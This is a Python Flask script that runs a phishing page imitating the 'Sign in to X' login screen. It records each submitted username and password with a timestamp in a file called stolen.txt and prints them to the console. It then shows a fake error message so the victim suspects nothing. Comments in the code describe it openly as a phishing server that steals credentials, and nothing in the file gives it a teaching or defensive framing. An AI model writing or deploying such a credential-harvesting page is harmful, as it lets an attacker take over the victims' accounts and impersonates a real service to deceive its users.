from flask import Flask, render_template_string, request
import datetime

app = Flask(__name__)

# Fake X Login Page (HTML)
HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>X - Log in</title>
    <style>
        body { background:#000; color:white; font-family:Arial; text-align:center; padding-top:50px; }
        .box { background:#1a1a1a; width:400px; margin:auto; padding:40px; border-radius:16px; }
        input { width:90%; padding:15px; margin:10px; background:#333; border:none; border-radius:8px; color:white; }
        button { width:90%; padding:15px; background:#1d9bf0; border:none; border-radius:9999px; color:white; font-size:18px; }
    </style>
</head>
<body>
    <div class="box">
        <h1>𝕏</h1>
        <h2>Sign in to X</h2>
        <form method="POST">
            <input type="text" name="username" placeholder="Phone, email or username" required><br>
            <input type="password" name="password" placeholder="Password" required><br>
            <button type="submit">Log in</button>
        </form>
    </div>
</body>
</html>
"""

@app.route('/', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')
        
        # Save stolen data on YOUR computer
        with open('stolen.txt', 'a') as f:
            f.write(f"Time: {datetime.datetime.now()}\n")
            f.write(f"Username: {username}\n")
            f.write(f"Password: {password}\n")
            f.write("-" * 50 + "\n")
        
        print(f"✅ STOLEN → Username: {username} | Password: {password}")
        
        return "Something went wrong. Please try again."   # Fake error

    return render_template_string(HTML_PAGE)

if __name__ == '__main__':
    print("Phishing server running... Open http://127.0.0.1:5000")
    app.run(debug=True)